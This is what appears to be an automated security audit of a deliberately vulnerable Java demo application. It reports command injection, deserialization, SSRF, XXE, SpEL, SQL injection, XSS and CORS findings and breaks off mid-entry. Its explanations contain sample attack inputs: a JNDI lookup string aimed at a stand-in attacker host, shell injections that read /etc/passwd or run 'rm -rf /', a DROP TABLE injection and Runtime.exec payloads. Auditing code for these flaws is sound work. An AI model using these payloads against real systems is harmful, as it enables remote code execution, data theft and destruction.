
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure RMI Server Configuration
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-501
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
```
- **Explanation**: The RMI server is exported without enabling authentication or encryption. By default, Java RMI uses unencrypted sockets and does not verify the identity of the client. This allows any network user to connect to the RMI registry (port 1099) and invoke methods on the `Server` object. While the current `sayHello` method is benign, the lack of security configuration (such as `java.rmi.server.useLocalHostname` or proper JAAS configuration for authentication) makes the service vulnerable to unauthorized access, potential denial of service, or exploitation if the `Hello` interface is extended with sensitive operations. Furthermore, RMI is inherently vulnerable to deserialization attacks if the client sends malicious serialized objects, which is not mitigated here.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` parameter is directly concatenated into a shell command string executed via `sh -c`. An attacker can supply a value like `; cat /etc/passwd` or `$(malicious_command)` to execute arbitrary system commands with the privileges of the application server.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
// ...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` header is retrieved from the HTTP request and concatenated into a `curl` command executed via `sh -c`. Since the `Host` header is fully controllable by the client, an attacker can inject shell metacharacters (e.g., `; cat /etc/passwd`) to achieve remote code execution.

### [HIGH] OS Command Injection via `filepath` parameter (Insufficient Sanitization)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
// ...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Although a filter (`SecurityUtil.cmdFilter`) is applied, the resulting string is still concatenated into a shell command. Unless `SecurityUtil.cmdFilter` is a perfect allow-list that rejects all shell metacharacters and special characters (which is rare and error-prone), this remains vulnerable to command injection. Blacklist-based filtering is generally considered insecure for command construction.

## src/main/java/org/joychou/controller/Cors.java

### [CRITICAL] Insecure CORS Configuration (Reflected Origin with Credentials)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects the `Origin` header directly into the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials` to `true`. This allows any malicious website (e.g., `https://evil.com`) to make cross-origin requests to this endpoint and read the sensitive response data (including user PII like name and phone number) using the victim's authenticated session cookies. This is a classic Cross-Site Request Forgery (CSRF) / CORS misconfiguration vulnerability.

### [MEDIUM] Insecure CORS Configuration (Wildcard Origin)
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: While `Access-Control-Allow-Origin: *` does not allow credentialed requests (cookies) by default, it allows any origin to read the response body. Since the endpoint returns sensitive user information (`info`), this exposes PII to any website that can make a request to this endpoint. Although less severe than the credential-enabled version, it still violates the principle of least privilege for cross-origin access.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Deserialization of Untrusted Data
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMeVul` endpoint takes a Base64-encoded cookie value, decodes it, and passes it directly to `ObjectInputStream.readObject()` without any validation or filtering of the deserialized classes. An attacker can craft a malicious serialized object (e.g., using ysoserial gadgets like CommonsCollections) and send it as the `rememberMe` cookie. When the server deserializes this object, it will execute arbitrary code, leading to Remote Code Execution (RCE).

### [CRITICAL] Insecure Deserialization via Jackson Default Typing
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `Jackson` endpoint enables `enableDefaultTyping()` on the `ObjectMapper` and deserializes user-supplied input (`payload`) into an `Object`. This configuration allows Jackson to instantiate arbitrary classes specified in the JSON payload. An attacker can provide a JSON payload that references a malicious class (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` as hinted in the comment) to trigger JNDI injection or other deserialization attacks, resulting in Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Deserialization via Fastjson
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application uses `com.alibaba.fastjson.JSON.parseObject` to deserialize user-controlled input (`params`) directly from the HTTP request body. Fastjson is notorious for its auto-type feature, which allows attackers to specify arbitrary Java classes via the `@type` field in the JSON payload. This can lead to Remote Code Execution (RCE) by instantiating malicious classes (e.g., `TemplatesImpl` as shown in the `main` method of the same file) that execute arbitrary code during deserialization. The presence of the `main` method with a known RCE payload confirms that the library version is vulnerable to this attack vector. An attacker can send a crafted JSON payload to the `/fastjson/deserialize` endpoint to execute arbitrary system commands on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method uses `file.getOriginalFilename()` directly in the file path without sanitization. An attacker can provide a filename containing path traversal sequences (e.g., `../../etc/cron.d/malicious` or `..\..\windows\system32\drivers\etc\hosts`) to write files to arbitrary locations on the server's filesystem. This can lead to Remote Code Execution (RCE) if the attacker can overwrite critical system files or place scripts in directories that are automatically executed (like cron jobs or web roots).

### [CRITICAL] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Similar to the previous vulnerability, the `uploadPicture` method also constructs the file path using the unsanitized `multifile.getOriginalFilename()`. Although there are checks for file extension and MIME type, these can often be bypassed or are not sufficient to prevent path traversal. An attacker can upload a file with a name like `../../var/www/html/shell.jsp` (if the server serves JSP) or other sensitive locations, leading to RCE or data corruption.

### [HIGH] Insecure File Upload (Arbitrary File Write)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-434
- **Evidence**:
```java
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file,
                               RedirectAttributes redirectAttributes) {
    ...
    byte[] bytes = file.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
    Files.write(path, bytes);
    ...
}
```
- **Explanation**: The `/file/upload` endpoint allows uploading any file type without any validation of the file content, extension, or MIME type. This is a classic insecure file upload vulnerability. An attacker can upload a web shell (e.g., `.jsp`, `.php`, `.asp`) or other malicious executable files. If the `/tmp/` directory is accessible via the web server or if the application serves files from this directory, this leads directly to Remote Code Execution. Even if not directly web-accessible, the lack of validation combined with the path traversal vulnerability makes this extremely dangerous.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Missing HttpOnly flag on JWT Cookie
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT cookie is set with `Secure` but lacks the `HttpOnly` flag. This allows client-side scripts (e.g., via Cross-Site Scripting) to read the authentication token via `document.cookie`. If an XSS vulnerability exists elsewhere in the application, an attacker can steal the JWT and impersonate the user.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell (JNDI Injection via Log4j)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The application directly logs user-controlled input (`token`) using Log4j. If the underlying Log4j version is vulnerable (2.0-beta9 through 2.14.1, or 2.15.0 with specific configurations), an attacker can supply a payload like `${jndi:ldap://attacker.com/exploit}` in the `token` parameter. This triggers a JNDI lookup, allowing the attacker to load remote code or exfiltrate data, leading to Remote Code Execution (RCE). The comment in the code explicitly references the Log4Shell exploit vector, confirming the presence of this vulnerability pattern.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
```
- **Explanation**: The `getImage` method accepts a `filepath` parameter directly from the user input without any validation or sanitization. This input is passed to `getImgBase64`, which uses it to construct a `File` object and read its contents. An attacker can supply a path like `../../etc/passwd` to read arbitrary files on the server's file system, leading to information disclosure.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via Unsafe Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
// ...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `vuln1` endpoint accepts user input from the HTTP request body and passes it directly to `ExpressRunner.execute()` without any sanitization or security restrictions. The code comments explicitly demonstrate a payload that allows loading arbitrary classes from a remote URL (`java.net.URLClassLoader`) and instantiating them. This allows an attacker to execute arbitrary Java code on the server, leading to full system compromise.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter is taken directly from the HTTP request and passed to `Runtime.getRuntime().exec()`. An attacker can supply arbitrary shell commands (e.g., `; cat /etc/passwd` or `$(whoami)` depending on how the OS parses the string, though `exec` with a single string on Unix often splits by whitespace, it still allows executing arbitrary binaries and arguments). This allows full remote code execution on the server.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The `cmd` parameter is passed directly to `/bin/sh -c`. This is a classic shell injection vulnerability. An attacker can execute any arbitrary shell command on the host system by manipulating the `cmd` query parameter (e.g., `cmd=whoami; rm -rf /`). This results in complete system compromise.

### [CRITICAL] Remote Code Execution via Unsafe YAML Deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The code uses SnakeYAML's default constructor, which allows instantiation of arbitrary Java objects. An attacker can provide a malicious YAML payload (e.g., using `!!javax.script.ScriptEngineManager`) to trigger remote code execution. This is a well-known critical vulnerability in SnakeYAML when `SafeConstructor` is not used.

### [CRITICAL] Remote Code Execution via Groovy Shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is passed directly to `GroovyShell.evaluate()`. Groovy is a dynamic language that can access the underlying Java runtime. An attacker can execute arbitrary Java code (e.g., `Runtime.getRuntime().exec("id")`) by supplying malicious Groovy code in the `content` parameter. This allows full remote code execution.

### [HIGH] Remote Code Execution via JavaScript Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is injected into a JavaScript `load()` function and executed via the Nashorn engine. While `load()` typically loads a local file or URL, the lack of input validation and the use of a script engine that has access to Java objects (in older versions or if configured insecurely) can lead to code execution. Even if restricted to loading, an attacker could potentially load a malicious script from a remote URL (if allowed) or manipulate the context. More critically, the `jsurl` is not sanitized, allowing potential injection into the script context if the engine allows it. However, the primary risk is that the script engine itself is a powerful execution environment. If the `jsurl` can be controlled to point to a malicious script, that script can execute arbitrary Java code via the `java.lang` package if not sandboxed.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
```
- **Explanation**: The `username` parameter is directly concatenated into the SQL query string without sanitization or parameterization. An attacker can supply a malicious `username` (e.g., `' OR '1'='1`) to manipulate the SQL logic, potentially bypassing authentication, extracting sensitive data (like passwords as seen in the response), or executing arbitrary database commands.

### [CRITICAL] SQL Injection via Improper PreparedStatement Usage
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is constructed by concatenating user input before preparation. This defeats the purpose of parameterized queries. The `?` placeholder is not used, so the input is treated as part of the SQL syntax rather than data, allowing SQL injection attacks identical to the previous vulnerability.

### [HIGH] SQL Injection via MyBatis Mapper (Implicit)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The method name `findByUserNameVuln01` and the context of the class (demonstrating SQL injection vulnerabilities) strongly indicate that the corresponding MyBatis XML mapper uses `${}` for string interpolation instead of `#{}` for parameter binding. This allows the `username` parameter to be injected directly into the SQL query, leading to data exposure or manipulation.

### [HIGH] SQL Injection via MyBatis Mapper (Implicit)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Similar to the previous case, the method name `findByUserNameVuln02` suggests the use of unsafe string interpolation in the MyBatis mapper. The `username` input is likely concatenated into a `LIKE` clause without proper escaping or parameterization, enabling SQL injection.

### [HIGH] SQL Injection via MyBatis Mapper (Implicit)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is passed to a mapper method named `findByUserNameVuln03`. In MyBatis, `ORDER BY` clauses cannot use `#{}` placeholders. If the mapper uses `${sort}` without validation, an attacker can inject arbitrary SQL into the `ORDER BY` clause (e.g., `id; DROP TABLE users--`), leading to data manipulation or denial of service.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `HttpUtils.URLConnection` without any validation or sanitization. This allows an attacker to force the server to make requests to internal network resources (e.g., `http://169.254.169.254/latest/meta-data/` for cloud metadata, or `http://127.0.0.1:8080/admin` for internal services). The Javadoc explicitly mentions `file:///etc/passwd` as a potential vector, indicating that protocol restrictions are not enforced, allowing local file read as well.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Similar to the previous endpoint, the `url` parameter is used directly in `HttpUtils.HttpURLConnection` without validation. This enables SSRF attacks against internal services and potentially local file access depending on the underlying implementation's protocol support.

### [CRITICAL] Server-Side Request Forgery (SSRF) and Local File Read
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
        URL u = new URL(url);
        // ...
        inputStream = u.openStream(); // send request
        // ...
    }
```
- **Explanation**: The `url` parameter is used to create a `java.net.URL` object and open a stream. `java.net.URL` supports multiple protocols including `file`, `http`, `https`, `ftp`, etc. An attacker can pass `url=file:///etc/passwd` to read sensitive local files or `url=http://169.254.169.254/` to access cloud metadata. There is no protocol restriction or IP validation.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpAsyncClients` without validation. This allows an attacker to trigger requests to internal network resources.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttpBanRedirects` without validation. Although redirects are banned, the initial request can still be directed to internal IPs or local files (if the underlying client supports it), enabling SSRF.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttp` without validation. This allows an attacker to force the server to make requests to internal network resources.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to Hutool's `HttpUtil.get` without validation. This allows an attacker to trigger requests to internal network resources.

### [HIGH] Server-Side Request Forgery (SSRF) via DNS Rebinding
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: This endpoint attempts to mitigate SSRF by checking the URL with `SecurityUtil.checkSSRFWithoutRedirect`. However, it sets `networkaddress.cache.negative.ttl` to `0`, which disables negative DNS caching. This makes the application vulnerable to DNS Rebinding attacks. An attacker can use a domain that resolves to a public IP during the check but to an internal IP (e.g., `127.0.0.1`) during the actual request, bypassing the SSRF protection.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) via Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
StringWriter swOut = new StringWriter();
Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The `template` parameter is taken directly from the user input (`@GetMapping("/velocity") public void velocity(String template)`) and passed to `Velocity.evaluate`. Apache Velocity allows arbitrary code execution through its template syntax (e.g., accessing `Runtime.getRuntime().exec()`). An attacker can supply a malicious template string to execute arbitrary system commands on the server, leading to full compromise of the application host.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection via Unrestricted Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` parameter is taken directly from the HTTP request and passed to `SpelExpressionParser.parseExpression()` without any sanitization or restriction. The resulting expression is evaluated using the default `StandardEvaluationContext` (implicitly used when no context is provided to `getValue()`), which allows full access to the Java runtime. An attacker can supply a payload such as `T(java.lang.Runtime).getRuntime().exec('malicious_command')` to achieve Remote Code Execution (RCE) on the server.

### [CRITICAL] SpEL Injection via StandardEvaluationContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: Similar to the previous vulnerability, the user-supplied `value` is parsed as a SpEL template and evaluated using `StandardEvaluationContext`. This context permits type references and method invocation, allowing an attacker to execute arbitrary system commands by providing a payload like `#{T(java.lang.Runtime).getRuntime().exec('malicious_command')}`. This leads to full compromise of the application server.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` parameter is directly concatenated into the redirect response without validation. An attacker can craft a URL like `http://victim.com/urlRedirect/redirect?url=http://malicious.com` to trick users into visiting a malicious site, potentially leading to phishing or credential theft.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/setHeader")
    @ResponseBody
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `url` parameter is directly set as the `Location` header without validation. This allows an attacker to redirect users to arbitrary external URLs, facilitating phishing attacks or bypassing security controls that rely on the application's domain.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/sendRedirect")
    @ResponseBody
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without validation. This enables an attacker to redirect users to malicious sites, which can be used for phishing or to bypass security mechanisms that trust the application's domain.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes a user-supplied parameter `xss` and returns it directly in the HTTP response body without any sanitization or encoding. Since the method is annotated with `@ResponseBody`, Spring MVC will write this string directly to the response. If the `Content-Type` is `text/html` (which is often the default or can be influenced by the client's `Accept` header in some configurations, or if the browser sniffs the content), an attacker can inject malicious JavaScript (e.g., `<script>alert(1)</script>`) which will execute in the victim's browser. This allows for session hijacking, credential theft, or defacement.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:58`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `show` method retrieves the value of the `xss` cookie and returns it directly in the response body without encoding. An attacker can first set a malicious payload in the cookie using the `/xss/stored/store` endpoint (lines 42-46). When a victim visits `/xss/stored/show`, the malicious script stored in the cookie is reflected in the response. If the response is interpreted as HTML, the script executes. This is a form of stored XSS because the payload persists in the cookie and is executed when the data is retrieved and rendered.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure Deserialization via XStream
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The application deserializes user-controlled XML input using XStream with `AnyTypePermission.ANY`. This configuration disables all security restrictions, allowing an attacker to craft a malicious XML payload that instantiates arbitrary classes (e.g., `Runtime` or `ProcessBuilder`) to achieve Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` is created without disabling external entity resolution or doctype declarations. An attacker can send a malicious XML payload containing an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files, perform SSRF, or cause Denial of Service.

### [CRITICAL] XML External Entity (XXE) Injection in JDOM2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilder` is instantiated without setting features to disable external entities. This allows an attacker to exploit XXE vulnerabilities to read sensitive files or access internal network resources.

### [CRITICAL] XML External Entity (XXE) Injection in DOM4J SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReader` is used without configuring it to disallow doctype declarations or external entities. This exposes the application to XXE attacks, allowing data exfiltration or remote code execution in some contexts.

### [CRITICAL] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is not configured to disable external general and parameter entities. An attacker can craft an XML payload to trigger XXE, leading to information disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `Digester` is used without setting features to prevent external entity resolution. This allows an attacker to exploit XXE vulnerabilities to read local files or perform SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is not configured to disable external entities or doctype declarations. This allows an attacker to send a malicious XML payload to read local files or access internal resources via XXE.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder with XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is configured to be XInclude aware but does not disable external entities. This combination allows an attacker to exploit XXE vulnerabilities, potentially leading to data exfiltration or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader via SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
